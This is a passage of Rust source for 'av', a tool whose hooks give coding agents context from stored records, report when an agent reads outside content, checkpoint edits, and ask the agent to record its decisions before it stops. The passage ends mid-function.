fn footprint_reason(added: &[(PathBuf, u64)], total: u64, task_dir: Option<&Path>) -> String {
    let mut list: Vec<String> = added
        .iter()
        .take(FOOTPRINT_PATHS)
        .map(|(p, b)| format!("{} ({})", p.display(), footprint::human(*b)))
        .collect();
    if added.len() > FOOTPRINT_PATHS {
        list.push(format!("and {} more", added.len() - FOOTPRINT_PATHS));
    }
    let what = format!(
        "av: this session added {} outside any task workspace: {}.",
        footprint::human(total),
        list.join(", ")
    );
    match task_dir.and_then(Path::parent) {
        Some(repo_dir) => format!(
            "{what} Build inside the workspace (removed when the task ends) or the repo's cache \
             {}, move it to $AV_SCRATCH, or remove it; then record where anything kept lives.",
            repo_dir.join(".cache").display()
        ),
        None => format!(
            "{what} Remove what is no longer needed, or say where anything kept lives and why."
        ),
    }
}

/// What other tasks recorded about the file about to be read or edited (each file of a Codex
/// `apply_patch`), as `additionalContext`, each record once per session and `reader`.
pub fn pre_read(client: &Client) {
    budgeted(
        client,
        "AV_HOOK_PRE_READ_SECS",
        PRE_READ_SECS,
        true,
        pre_read_in,
    );
}

fn pre_read_in(client: &Client) {
    let input = hook_input();
    if is_antigravity(&input) {
        println!("{{}}");
        return;
    }
    if !first_copy("pre-read", &input) {
        return;
    }
    let Some(start) = start_dir(&input) else {
        return;
    };
    // in a task, its records route and its session; else the repo's memory and the host's session
    let task = taskfile::find(&start);
    let in_task = task.is_some();
    let (dir, route, session) = match task {
        Some((dir, tf)) => (dir, format!("/v1/tasks/{}/records/at", tf.task), tf.session),
        None => {
            let Some(session) = session_id_of(&input) else {
                return;
            };
            let Ok(Some((root, repo))) = crate::local::known_repo(client, &start) else {
                return;
            };
            // for a session whose start got no answer, so its stop still asks for records
            remember_memory_start(client, &session, &root, &repo, None);
            let route = format!("/v1/repos/{}/records/at", crate::urlencode(&repo));
            (root, route, memory_ledger(&session, None))
        }
    };
    let session = reader(&input, session);
    let who = Who::of(&input);
    let (by, checkout) = (by(&input).unwrap_or_default(), checkout_id(&dir));
    let mut found = Vec::new();
    for file in tool_files(&input) {
        let Some(path) = repo_path(&file, &dir) else {
            continue;
        };
        let mut query = vec![
            ("path", path.as_str()),
            ("session", session.as_str()),
            ("by", by.as_str()),
            ("checkout", checkout.as_str()),
        ];
        // nobody is half done with a file that is committed here
        if !in_task && client.given_up().is_none() && committed(&dir, &file) {
            query.push(("clean", "true"));
        }
        who.add_to(&mut query);
        match client.get(&route, &query) {
            Ok(r) => {
                let md = r["markdown"].as_str().unwrap_or_default();
                if !md.is_empty() {
                    found.push(md.to_owned());
                }
            }
            Err(e) => {
                eprintln!("av: hook pre-read: {e}");
                break;
            }
        }
    }
    if !found.is_empty() {
        let event = input["hook_event_name"].as_str().unwrap_or("PreToolUse");
        let md = found.join("\n");
        println!(
            "{}",
            json!({"hookSpecificOutput": {"hookEventName": event, "additionalContext": md}})
        );
    }
}

/// What is recorded about the message the person just sent, as `additionalContext` beside it, each
/// record once per session. Outside a task only: a task's pack is made for its goal, while the
/// memory pack at session start is made before anyone has asked for anything. Silent when no
/// record is about the message or the daemon is on another machine, and never a reason to hold the
/// message back.
pub fn prompt(client: &Client) {
    budgeted(client, "AV_HOOK_PROMPT_SECS", PROMPT_SECS, true, prompt_in);
}

fn prompt_in(client: &Client) {
    let input = hook_input();
    if is_antigravity(&input) {
        println!("{{}}");
        return;
    }
    // Grok Build and Cursor run Claude Code's hooks too, and nothing shows that their model reads
    // this answer: the notes would count as told
    if is_grok(&input) || is_cursor(&input) {
        return;
    }
    // what a person writes stays on their computer: Margincode Cloud promises 30 days' notice
    // before it takes a new kind of data
    if !crate::login::on_this_machine(client.base()) {
        return;
    }
    let text: String = (input["prompt"].as_str().unwrap_or_default().trim())
        .chars()
        .take(PROMPT_CHARS)
        .collect();
    let (Some(start), Some(session)) = (start_dir(&input), session_id_of(&input)) else {
        return;
    };
    if text.is_empty() || taskfile::find(&start).is_some() || !first_copy("prompt", &input) {
        return;
    }
    let Ok(Some((_, repo))) = crate::local::known_repo(client, &start) else {
        return;
    };
    let who = Who::of(&input);
    let body = json!({
        "text": text, "session": memory_ledger(&session, None), "tool": who.tool, "model": who.model,
    });
    let route = format!("/v1/repos/{}/records/about", crate::urlencode(&repo));
    match client.post(&route, &body) {
        Ok(r) => {
            let md = r["markdown"].as_str().unwrap_or_default();
            if !md.is_empty() {
                println!(
                    "{}",
                    json!({"hookSpecificOutput": {
                        "hookEventName": "UserPromptSubmit", "additionalContext": md,
                    }})
                );
            }
        }
        Err(e) => eprintln!("av: hook prompt: {e}"),
    }
}

/// After a tool that reads outside the repository, tells the daemon so for the task's session
/// (`POST /v1/tasks/{id}/outside`): its later records are stored with the kind. Silent to the
/// agent.
///
/// Task or not, the kind goes into the conversation's memory (`seen_dir`), and in a task every
/// kind the conversation read that the task was not told yet is sent first: what an agent read
/// before `av task start`, or in the task it worked on before, reaches the task. Only then, once,
/// is the session announced as covered, and only for a conversation av saw begin.
///
/// A report that does not arrive (the daemon down, older, slow, or skipped after a timeout) is
/// kept on this machine (`outside_lost_dir`) and sent again by a later run; until it arrives,
/// every write av makes to the task says `outside_lost`, so the daemon never stores "nothing
/// outside read" for it, and the session is not announced.
pub fn outside(client: &Client) {
    budgeted(
        client,
        "AV_HOOK_OUTSIDE_SECS",
        OUTSIDE_SECS,
        true,
        outside_in,
    );
}

fn outside_in(client: &Client) {
    let input = hook_input();
    if host_of(&input) != Host::Claude {
        println!("{{}}");
    }
    let home = crate::local::av_home();
    let seen = session_id_of(&input).and_then(|c| vouched(&home, &c));
    let found = start_dir(&input).and_then(|d| taskfile::find(&d));
    let session = found.as_ref().map_or("", |(_, tf)| tf.session.as_str());
    let now = outside_body(session, &input);
    if let Some(dir) = &seen {
        refresh(&dir.join(SEEN_START));
        if let Some(body) = &now {
            keep_lost(dir, body);
        }
    }
    let Some((_, tf)) = found else {
        return;
    };
    let Some(lost_dir) = outside_lost_dir(&home, &tf.task) else {
        return;
    };
    let mut reports = seen
        .as_deref()
        .map(|d| untold(d, &tf.task))
        .unwrap_or_default();
    if let Some(body) = now
        && !reports.iter().any(|(_, r)| *r == report_of(&body))
    {
        reports.push((None, report_of(&body)));
    }
    let lost = lost_reports(&lost_dir);
    // once per session: this hook runs, so the session is covered (`provenance::outside_of`)
    let announced = session_file(&tf.session, "outside-hook");
    let installed = Who::of(&input)
        .tool
        .filter(|_| seen.is_some() && !announced.exists());
    if reports.is_empty() && lost.is_empty() && installed.is_none() {
        return;
    }
    if !first_copy("outside", &input) {
        return;
    }
    let path = format!("/v1/tasks/{}/outside", tf.task);
    if !tell(client, &tf.task, &tf.session, reports, &lost_dir) {
        return;
    }
    for (file, mut report) in lost {
        report["session"] = json!(tf.session);
        if let Err(e) = client.post(&path, &report) {
            eprintln!("av: hook outside: a report kept from before: {e}");
            return;
        }
        let _ = std::fs::remove_file(file);
    }
    if let Some(tool) = installed {
        let said = client.post(&path, &json!({"session": tf.session, "installed": tool}));
        match said {
            Ok(_) => {
                let saved = announced
                    .parent()
                    .map_or(Ok(()), std::fs::create_dir_all)
                    .and_then(|()| std::fs::write(&announced, &tf.task));
                if let Err(e) = saved {
                    eprintln!("av: hook outside: cannot save {}: {e}", announced.display());
                }
            }
            Err(e) => eprintln!("av: hook outside: {e}"),
        }
    }
}

/// Posts each report to `task` for `session`, in order; from the first the daemon does not take,
/// keeps the rest in `lost_dir` for a later run. A report from a conversation's memory (its
/// file given) is marked told to the task once sent or kept. `false` when any was kept.
fn tell(
    client: &Client,
    task: &str,
    session: &str,
    reports: Vec<(Option<PathBuf>, Value)>,
    lost_dir: &Path,
) -> bool {
    let path = format!("/v1/tasks/{task}/outside");
    let mut delivered = true;
    for (file, report) in reports {
        if delivered {
            let mut body = report.clone();
            body["session"] = json!(session);
            if let Err(e) = client.post(&path, &body) {
                eprintln!("av: hook outside: {e}");
                delivered = false;
            }
        }
        if !delivered {
            keep_lost(lost_dir, &report);
        }
        if let Some(file) = file {
            mark_told(&file, task);
        }
    }
    delivered
}

/// The file in a conversation's memory that says av saw the conversation begin.
const SEEN_START: &str = "start";

/// What one Claude Code conversation read outside the repository, kept on this machine so the
/// tasks it works on later are told (`untold`): `<av home>/outside-seen/<session_id>/`, one file
/// per kind (and MCP tool name) as `keep_lost` writes them, never a URL, a command or content;
/// `<report>.<task>.told` once a task was told; and `start`. Claude Code keeps a conversation's
/// `session_id` across a compaction, so the memory outlives one; `/clear` starts a new
/// conversation with an empty context. Pruned 7 days after the conversation's last matched tool
/// call (`prune_session_files`).
fn seen_dir(home: &Path, conversation: &str) -> Option<PathBuf> {
    let name = file_safe(conversation);
    (!name.is_empty()).then(|| home.join("outside-seen").join(name))
}

/// Written by the session-start hook of an install with the outside hook when the conversation
/// begins with an empty context (`startup`, `clear`): from then on every outside read of it is
/// in its memory.
fn begin_seen(home: &Path, conversation: &str) {
    let Some(dir) = seen_dir(home, conversation) else {
        return;
    };
    if let Err(e) = private_dir(&dir).and_then(|()| write_private(&dir.join(SEEN_START), b"")) {
        eprintln!("av: hook session-start: cannot keep {}: {e}", dir.display());
    }
}

/// The conversation's memory, if av saw it begin. A conversation without one (forked, resumed
/// after its memory was pruned, started before this av or before the outside hook was
/// installed) is one av cannot vouch for: none of its sessions is announced as covered, and
/// av's writes for it say their `outside` is unknown.
fn vouched(home: &Path, conversation: &str) -> Option<PathBuf> {
    seen_dir(home, conversation).filter(|d| d.join(SEEN_START).is_file())
}

/// The conversation's reports that `task` was not told yet, with their files.
fn untold(seen: &Path, task: &str) -> Vec<(Option<PathBuf>, Value)> {
    lost_reports(seen)
        .into_iter()
        .filter(|(file, _)| !told_file(file, task).exists())
        .map(|(file, report)| (Some(file), report))
        .collect()
}

fn told_file(report: &Path, task: &str) -> PathBuf {
    report.with_extension(format!("{task}.told"))
}

fn mark_told(report: &Path, task: &str) {
    if let Err(e) = write_private(&told_file(report, task), b"") {
        eprintln!("av: hook outside: cannot keep {}: {e}", report.display());
    }
}

fn refresh(file: &Path) {
    let _ = std::fs::File::options()
        .write(true)
        .open(file)
        .and_then(|f| f.set_modified(SystemTime::now()));
}

/// Before a write av makes to `task` under `session`: tells the task what the agent's Claude Code
/// conversation read that it was not told yet (`CLAUDE_CODE_SESSION_ID`, which Claude Code sets
/// for its Bash commands, code.claude.com/docs/en/env-vars), and says whether the write's
/// `outside` must be stored as unknown (`outside_lost`): a report is still waiting, or the
/// conversation is one av cannot vouch for. Without the variable, only the first.
pub fn outside_unknown(client: &Client, task: &str, session: &str) -> bool {
    let conversation = std::env::var("CLAUDE_CODE_SESSION_ID")
        .ok()
        .filter(|c| !c.trim().is_empty());
    outside_unknown_for(client, task, session, conversation.as_deref())
}

fn outside_unknown_for(
    client: &Client,
    task: &str,
    session: &str,
    conversation: Option<&str>,
) -> bool {
    let home = crate::local::av_home();
    if let (Some(conversation), Some(lost_dir)) = (conversation, outside_lost_dir(&home, task)) {
        let Some(seen) = vouched(&home, conversation) else {
            return true;
        };
        tell(client, task, session, untold(&seen, task), &lost_dir);
    }
    outside_lost(task)
}

/// Where reports for `task` that did not reach the daemon wait: one file each under `home`;
/// `None` for a task id that is not a plain id.
fn outside_lost_dir(home: &Path, task: &str) -> Option<PathBuf> {
    let plain = !task.is_empty() && task.chars().all(|c| c.is_ascii_hexdigit() || c == '-');
    plain.then(|| home.join("outside-lost").join(task))
}

/// Keeps `body`'s kind and tool, not its session (a later run sends its own). One file per
/// report, named after it, created whole: two hooks keeping the same report write one file.
fn keep_lost(dir: &Path, body: &Value) {
    let report = report_of(body).to_string();
    let name: String = Sha256::digest(report.as_bytes())
        .iter()
        .take(8)
        .map(|b| format!("{b:02x}"))
        .collect();
    let tmp = dir.join(format!(".{name}.{}.tmp", std::process::id()));
    let kept = private_dir(dir)
        .and_then(|()| write_private(&tmp, report.as_bytes()))
        .and_then(|()| std::fs::rename(&tmp, dir.join(format!("{name}.json"))));
    if let Err(e) = kept {
        let _ = std::fs::remove_file(&tmp);
        eprintln!("av: hook outside: cannot keep the report: {e}");
    }
}

/// A report as it is kept: its kind and MCP tool, nothing else.
fn report_of(body: &Value) -> Value {
    json!({"kind": body["kind"], "tool": body["tool"]})
}

/// Readable by this user only: what a conversation read is nobody else's business.
fn private_dir(dir: &Path) -> std::io::Result<()> {
    let mut builder = std::fs::DirBuilder::new();
    builder.recursive(true);
    #[cfg(unix)]
    std::os::unix::fs::DirBuilderExt::mode(&mut builder, 0o700);
    builder.create(dir)
}

fn write_private(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create(true).truncate(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::mode(&mut options, 0o600);
    options.open(path)?.write_all(bytes)
}

fn lost_reports(dir: &Path) -> Vec<(PathBuf, Value)> {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut reports: Vec<(PathBuf, Value)> = entries
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.extension().is_some_and(|x| x == "json"))
        .filter_map(|p| {
            let report = serde_json::from_str(&std::fs::read_to_string(&p).ok()?).ok()?;
            Some((p, report))
        })
        .collect();
    reports.sort_by(|a, b| a.0.cmp(&b.0));
    reports
}

/// A report of `task`'s outside content has not reached the daemon yet: av's writes to the task
/// say so (`outside_lost`), and the daemon stores them as unknown unless the task has kinds.
pub fn outside_lost(task: &str) -> bool {
    outside_lost_dir(&crate::local::av_home(), task).is_some_and(|d| !lost_reports(&d).is_empty())
}

/// What a tool call tells the daemon, if it read outside content: `session`, `kind` (`web`,
/// `mcp`, `download`) and, for `mcp`, the tool's name. Nothing else of the payload.
fn outside_body(session: &str, input: &Value) -> Option<Value> {
    let tool = input["tool_name"].as_str()?;
    let mut body = json!({"session": session});
    match tool {
        "WebFetch" | "WebSearch" => body["kind"] = json!("web"),
        "Bash" | "PowerShell" => {
            let command = input["tool_input"]["command"].as_str()?;
            if !margincode_core::screen::downloads(command) {
                return None;
            }
            body["kind"] = json!("download");
        }
        t if t.starts_with("mcp__") && !own_mcp_tool(t) => {
            body["kind"] = json!("mcp");
            body["tool"] = json!(margincode_core::provenance::tool_name(t)?);
        }
        _ => return None,
    }
    Some(body)
}

/// av's own MCP tools, as `av init` (server `av`) and the Claude Code plugin name them.
fn own_mcp_tool(name: &str) -> bool {
    name.starts_with("mcp__av__") || name.starts_with("mcp__plugin_margincode_av__")
}

pub fn post_edit(client: &Client, agent: &str) {
    budgeted(
        client,
        "AV_HOOK_POST_EDIT_SECS",
        POST_EDIT_SECS,
        true,
        |c| post_edit_in(c, agent),
    );
}

fn post_edit_in(client: &Client, agent: &str) {
    let input = hook_input();
    if !first_copy("post-edit", &input) {
        return;
    }
    let host = host_of(&input);
    match (host, post_edit_body(client, agent, &input)) {
        (Host::Antigravity, said) => {
            if let Some(text) = said {
                eprintln!("{text}");
            }
            println!("{{}}");
        }
        (Host::Claude, None) => {}
        (Host::Cursor, None) => println!("{{}}"),
        (_, Some(text)) => println!("{}", context_output(&input, "PostToolUse", &text)),
    }
}

/// What the agent is told after the edit, if anything.
fn post_edit_body(client: &Client, agent: &str, input: &Value) -> Option<String> {
    let start = start_dir(input)?;
    let Some((dir, mut tf)) = taskfile::find(&start) else {
        return report_edits(client, input, &start);
    };
    // a named agent whose claim was taken over checkpoints nothing, and is told on every edit:
    // a refusal on stderr reaches nobody
    let generation = match claim(&tf, agent) {
        taskfile::Claim::TakenBy(owner) => {
            return Some(format!("av: {}", taskfile::taken_over(owner, agent)));
        }
        taskfile::Claim::Holds(generation) => generation,
    };
    // no lock, no git and no stamp for a checkpoint that would not be sent: the stamp would
    // debounce the first real one
    if let Some(e) = client.given_up() {
        eprintln!("av: hook post-edit: checkpoint failed: {e}");
        return None;
    }
    let now = now_ms();
    if tf
        .last_checkpoint_ms
        .is_some_and(|t| now.saturating_sub(t) < DEBOUNCE_MS)
    {
        return None;
    }
    // stamp first, so a burst of edits right behind this one is debounced too
    if let Err(e) = taskfile::update(&dir, &tf, |f| f.last_checkpoint_ms = Some(now)) {
        eprintln!("av: hook post-edit: cannot update {}: {e}", taskfile::NAME);
    }
    tf.last_checkpoint_ms = Some(now);
    match crate::remote::checkpoint_task(client, &tf.task, generation, &dir) {
        Ok(answer) => notices_text(&answer),
        // the daemon's own fence (an unnamed hook under an older file, a claim since the read)
        Err(e) if e.to_string().contains("claim lost") => Some(format!("av: {e}")),
        Err(e) => {
            eprintln!("av: hook post-edit: checkpoint failed: {e}");
            None
        }
    }
}

/// Without a task: tells the daemon which functions the edit changed, by name, and the agent who
/// else is changing them.
fn report_edits(client: &Client, input: &Value, start: &Path) -> Option<String> {
    let by = by(input)?;
    let session = reader(input, memory_ledger(&session_id_of(input)?, None));
    let (root, repo) = crate::local::known_repo(client, start).ok()??;
    let route = format!("/v1/repos/{}/edits", crate::urlencode(&repo));
    let checkout = checkout_id(&root);
    let tool = Who::of(input).tool;
    let mut notices = vec![];
    for file in tool_files(input) {
        let Some(path) = repo_path(&file, &root) else {
            continue;
        };
        let text = std::fs::read_to_string(&file).unwrap_or_default();
        let functions = crate::edited::functions(input, &file, &path, &text);
        let edit = json!({"by": by, "session": session, "checkout": checkout, "tool": tool,
                          "path": path, "functions": functions});
        match client.post(&route, &edit) {
            Ok(answer) => notices.extend(answer["notices"].as_array().cloned().unwrap_or_default()),
            Err(e) => {
                eprintln!("av: hook post-edit: {e}");
                break;
            }
        }
    }
    notices_text(&json!({ "notices": notices }))
}

/// Tells the daemon that a conversation ended, so that the next one here is not told of its edits
/// as work in progress (`live.rs`). A new conversation in the same window (`/clear`) ends the one
/// before it too. Nothing is said to anyone: the session is over.
pub fn session_end(client: &Client) {
    budgeted(
        client,
        "AV_HOOK_SESSION_END_SECS",
        SESSION_END_SECS,
        true,
        |client| {
            let input = hook_input();
            if host_of(&input) != Host::Claude {
                println!("{{}}");
            }
            let dir = start_dir(&input);
            if let Some(dir) = &dir {
                crate::checks::follow(client, dir);
            }
            let (Some(session), Some(dir)) = (session_id_of(&input), dir) else {
                return;
            };
            let Ok(Some((_, repo))) = crate::local::known_repo(client, &dir) else {
                return;
            };
            let route = format!("/v1/repos/{}/edits/end", crate::urlencode(&repo));
            if let Err(e) = client.post(&route, &json!({"by": session})) {
                eprintln!("av: hook session-end: {e}");
            }
        },
    );
}

/// Which agent this is among those that edit without a task (`reader`).
fn by(input: &Value) -> Option<String> {
    Some(reader(input, session_id_of(input)?))
}

/// Who reads in `session`: the conversation, or behind it the agent that it sent (Claude Code's
/// `agent_id`). Neither sees what the other was shown.
fn reader(input: &Value, session: String) -> String {
    match input["agent_id"].as_str() {
        Some(agent) => format!("{session}/{agent}"),
        None => session,
    }
}

/// Names the folder `root` on this machine without telling its path: two sessions with one id
/// write to the same files. Empty when it cannot be known.
fn checkout_id(root: &Path) -> String {
    let file = crate::local::av_home().join("machine");
    let read = || {
        std::fs::read_to_string(&file)
            .ok()
            .filter(|id| !id.is_empty())
    };
    let machine = read().or_else(|| {
        std::fs::create_dir_all(crate::local::av_home()).ok()?;
        let new = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&file);
        match new {
            Ok(mut f) => {
                let id = uuid::Uuid::new_v4().to_string();
                f.write_all(id.as_bytes()).ok()?;
                Some(id)
            }
            Err(_) => read(),
        }
    });
    let (Some(machine), Some(root)) = (machine, crate::local::real(root)) else {
        return String::new();
    };
    Sha256::digest(format!("{machine}\n{}", root.display()))
        .iter()
        .take(8)
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// What a checkpoint's or a submit's answer has for the agent about others on the same code.
pub fn notices_text(answer: &Value) -> Option<String> {
    let lines: Vec<&str> = answer["notices"]
        .as_array()?
        .iter()
        .filter_map(Value::as_str)
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .collect();
    if lines.is_empty() {
        return None;
    }
    Some(format!("av: {}", lines.join("\nav: ")))
}

/// `md` for the agent after a tool call: Cursor's `additional_context`, else Claude Code's (and
/// Codex's) `hookSpecificOutput` under the payload's event, `default_event` without one.
fn context_output(input: &Value, default_event: &str, md: &str) -> String {
    if is_cursor(input) {
        return json!({"additional_context": md}).to_string();
    }
    let event = input["hook_event_name"].as_str().unwrap_or(default_event);
    json!({"hookSpecificOutput": {"hookEventName": event, "additionalContext": md}}).to_string()
}

const NUDGE_SYMBOLS: usize = 8;

/// How long `stop` waits for work, in seconds (`AV_HOOK_WAIT_SECS`); 0 turns the wait off.
pub(crate) const DEFAULT_WAIT_SECS: u64 = 600;
const DEFAULT_MAX_CONTINUES: u32 = 20;
/// Seconds between two looks at the backlog while waiting, as in `av watch`'s default.
const POLL: Duration = Duration::from_secs(15);

fn env_number<T: std::str::FromStr>(name: &str, default: T) -> T {
    std::env::var(name)
        .ok()
        .and_then(|v| v.trim().parse().ok())
        .unwrap_or(default)
}

/// Seconds past the wait that the Stop hook may run before Claude Code cancels it (a canceled hook's
/// output is discarded, so the timeout must exceed the wait).
const STOP_TIMEOUT_MARGIN: u64 = 60;

pub fn stop_timeout_for(wait: u64) -> u64 {
    wait.saturating_add(STOP_TIMEOUT_MARGIN)
}

/// What `av init` writes, matching `integrations/claude-code/install.sh`.
pub fn stop_timeout_secs() -> u64 {
    stop_timeout_for(env_number("AV_HOOK_WAIT_SECS", DEFAULT_WAIT_SECS))
}

/// The timeout `av init` gives the hook `sub`, in seconds: its budget on the daemon (at session
/// start the longer one, since a later `av login` changes the address, not this file) plus what it
/// does on this machine besides, so the host never cancels a hook that is still within its
/// budget (a cancelled hook's output is lost) and a hung one stops the agent for less than the
/// hosts' default 600 s. Session start adds the footprint snapshot (`AV_FOOTPRINT_SECS`);
/// post-edit a remote checkout's git steps; pre-read and prompt starting up.
pub fn timeout_secs(sub: &str) -> u64 {
    match sub {
        "session-start" => env_number("AV_HOOK_SESSION_START_SECS", SESSION_START_AWAY_SECS)
            .saturating_add(env_number("AV_FOOTPRINT_SECS", 20))
            .saturating_add(10),
        "pre-read" => env_number("AV_HOOK_PRE_READ_SECS", PRE_READ_SECS).saturating_add(7),
        "prompt" => env_number("AV_HOOK_PROMPT_SECS", PROMPT_SECS).saturating_add(7),
        "post-edit" => env_number("AV_HOOK_POST_EDIT_SECS", POST_EDIT_SECS).saturating_add(25),
        "outside" => env_number("AV_HOOK_OUTSIDE_SECS", OUTSIDE_SECS).saturating_add(8),
        "session-end" => env_number("AV_HOOK_SESSION_END_SECS", SESSION_END_SECS).saturating_add(1),
        "idle" => stop_timeout_for(env_number("AV_HOOK_IDLE_SECS", IDLE_SECS)),
        _ => stop_timeout_secs(),
    }
}

/// Before the agent ends its turn (Claude Code `Stop`), two checks, at most one block per call:
/// 1. if the task has changes that no record explains, block once per agent session and ask for
///    the decisions and dead ends behind them (records that are never written are the likelier
///    way knowledge fails to reach the next agent);
/// 2. else, if av has work that fits this agent (a dry run of `next`, like `av watch`), block
///    with a reason that tells it to call `start_task`, waiting up to `AV_HOOK_WAIT_SECS` for
///    work to appear. The wait costs no model tokens. `AV_HOOK_MAX_CONTINUES` caps how often one
///    session is continued, so the loop always ends.
///
/// Before both, task or not: when the session added more than `AV_FOOTPRINT_WARN_MB` outside any
/// task workspace since it started, block once and say where (`footprint_stop`).
///
/// Without a task, in a repo the daemon has, it asks once for the session's records when the
/// checkout changed and the repo's memory gained none (`memory_nudge`).
///
/// Any failure allows the stop, and any other directory without a task is silent.
pub fn stop(client: &Client, agent: &str) {
    budgeted(client, "AV_HOOK_STOP_SECS", STOP_SECS, false, |c| {
        stop_in(c, agent)
    });
}

/// Cursor submits `followup_message` as the next user message. Gemini CLI prints "Agent execution
/// blocked: " and the `systemMessage`, and then that the request failed.
fn print_stop_continue(host: Host, reason: &str) {
    let answer = match host {
        Host::Claude if gemini_hook() => json!({"decision": "block", "reason": reason,
            "systemMessage": "this is no error. av asks Gemini for one more step before it stops, \
                              such as a note of what it learned"}),
        Host::Claude => json!({"decision": "block", "reason": reason}),
        Host::Antigravity => json!({"decision": "continue", "reason": reason}),
        Host::Cursor => json!({"followup_message": reason}),
    };
    println!("{answer}");
}

fn stop_in(client: &Client, agent: &str) {
    let input = hook_input();
    if !first_copy("stop", &input) {
        return;
    }
    let host = host_of(&input);
    if !stop_body(client, agent, &input, host) && host != Host::Claude {
        println!("{{}}");
    }
}

/// Returns whether a stop decision was printed.
fn stop_body(client: &Client, agent: &str, input: &Value, host: Host) -> bool {
    if host == Host::Antigravity
        && matches!(
            input["terminationReason"].as_str(),
            Some("USER_CANCELED" | "ERROR")
        )
    {
        return false;
    }
    if host == Host::Cursor && input["status"].as_str().is_some_and(|s| s != "completed") {
        return false;
    }
    // Grok runs the hook once more when the session closes, and reads no answer
    if is_grok(input) && input["reason"].as_str().is_some_and(|r| r != "end_turn") {
        return false;
    }
    let found = start_dir(input).and_then(|d| taskfile::find(&d));
    let session = session_id_of(input).or_else(|| found.as_ref().map(|(_, tf)| tf.session.clone()));
    if let Some(session) = &session
        && footprint_stop(client, agent, session, found.as_ref(), host)
    {
        return true;
    }
    let Some((dir, mut tf)) = found else {
        return !continued(input) && memory_nudge(client, input, host);
    };
    let session = session.unwrap_or_else(|| tf.session.clone());
    // a named agent whose claim was taken over is told once per session, in place of the record
    // nudge (its checkpoint would be refused); a Stop hook can only say so by blocking (T1a). It
    // is told even on a stop that a block continued: the mark keeps it to once. Then it may stop:
    // nothing here is its work, and the file's counters are the new owner's.
    if let taskfile::Claim::TakenBy(owner) = claim(&tf, agent) {
        if tf.told_session.as_deref() != Some(session.as_str()) {
            let reason = format!("av: {}", taskfile::taken_over(owner, agent));
            if let Err(e) = taskfile::update(&dir, &tf, |f| {
                f.told_session = Some(session.clone());
            }) {
                eprintln!("av: hook stop: cannot update {}: {e}", taskfile::NAME);
            }
            print_stop_continue(host, &reason);
            return true;
        }
        return false;
    } else if tf.nudged_session.as_deref() == Some(session.as_str()) {
        draft_note(client, agent, &dir, &mut tf, &session, input);
    } else if !continued(input)
        && nudge_to_record(client, agent, &dir, &mut tf, &session, host, input)
    {
        return true;
    }
    keep_busy(
        client,
        agent,
        agent_named() || grok_hook(),
        &dir,
        &mut tf,
        &session,
        host,
    )
}

/// The host continues a stop another Stop hook blocked (Claude Code's `stop_hook_active`, the
/// others' equivalents).
fn continued(input: &Value) -> bool {
    input["stop_hook_active"] == true
        || input["continuationActive"] == true
        || input["loop_count"].as_u64().unwrap_or(0) > 0
}

fn nudge_to_record(
    client: &Client,
    agent: &str,
    dir: &std::path::Path,
    tf: &mut TaskFile,
    session: &str,
    host: Host,
    input: &Value,
) -> bool {
    if tf.nudged_session.as_deref() == Some(session) {
        return false;
    }
    // the last edits may be inside post-edit's debounce
    let generation = match claim(tf, agent) {
        taskfile::Claim::Holds(generation) => generation,
        taskfile::Claim::TakenBy(_) => return false,
    };
    let notices = match crate::remote::checkpoint_task(client, &tf.task, generation, dir) {
        Ok(answer) => notices_text(&answer),
        Err(e) => {
            eprintln!("av: hook stop: checkpoint failed: {e}");
            return false;
        }
    };
    let r = match client.get(&format!("/v1/tasks/{}/unrecorded", tf.task), &[]) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("av: hook stop: {e}");
            return false;
        }
    };
    let syms: Vec<&str> = r["unrecorded_symbols"]
        .as_array()
        .map(|a| a.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default();
    if r["status"] != "open" || syms.is_empty() {
        if let Some(notices) = &notices {
            print_stop_continue(host, notices);
        }
        return notices.is_some();
    }
    let words = last_message(input)
        .filter(|_| drafts_on())
        .map(|m| m.chars().take(DRAFT_TEXT_CHARS).collect::<String>());
    if let Err(e) = taskfile::update(dir, tf, |f| {
        f.nudged_session = Some(session.to_owned());
        f.draft_text = words.clone();
    }) {
        eprintln!("av: hook stop: cannot update {}: {e}", taskfile::NAME);
    }
    tf.nudged_session = Some(session.to_owned());
    tf.draft_text = words;
    let mut names = syms[..syms.len().min(NUDGE_SYMBOLS)].join(", ");
    if syms.len() > NUDGE_SYMBOLS {
        names.push_str(&format!(" and {} more", syms.len() - NUDGE_SYMBOLS));
    }
    let mut reason = notices.map(|n| n + "\n").unwrap_or_default();
    let (record, submit) = if saves_with_tool(input) {
        (
            format!(
                "av's MCP tool `record` with {{\"task_id\": \"{}\", kind, summary, anchors}}",
                tf.task
            ),
            "its tool `submit` with `records`",
        )
    } else {
        (
            "`av record --json -` with [{kind, summary, anchors}]".to_owned(),
            "`av submit --record \"decision: ... @ path:Symbol\"`",
        )
    };
    reason.push_str(&format!(
        "av: no record explains your changes to {names}. Record why in one call so the next \
         agent does not redo or undo it: {record} (summary ≤ {MAX_SUMMARY_CHARS} chars, rest in \
         body: {CHECK_ASK}; kind attempt for a dead end), or {submit} if done. Then end your turn \
         in a line; do not recap. If nothing is worth recording, say so and stop."
    ));
    print_stop_continue(host, &reason);
    true
}

/// How much of an agent's closing words a draft keeps.
const DRAFT_TEXT_CHARS: usize = 4000;
/// A later stop's own closing words stand in for those saved at the nudge only when they say
/// at least this much: "Done." explains nothing.
const DRAFT_MIN_CHARS: usize = 200;

/// `AV_DRAFT_NOTES=0` turns drafted notes off.
fn drafts_on() -> bool {
    std::env::var("AV_DRAFT_NOTES").map_or(true, |v| v.trim() != "0")
}

/// The text of the agent's last message, which Claude Code's `Stop` input carries.
fn last_message(input: &Value) -> Option<&str> {
    input["last_assistant_message"]
        .as_str()
        .filter(|m| !m.trim().is_empty())
}

/// The first line of `text` that says something, without markdown's markers: headings, a list
/// bullet or number, emphasis and code ticks.
fn plain_first_line(text: &str) -> Option<String> {
    text.lines().find_map(|line| {
        let mut l = line.trim().trim_start_matches('#').trim_start();
        if let Some(rest) = ["- ", "* ", "+ "].iter().find_map(|b| l.strip_prefix(b)) {
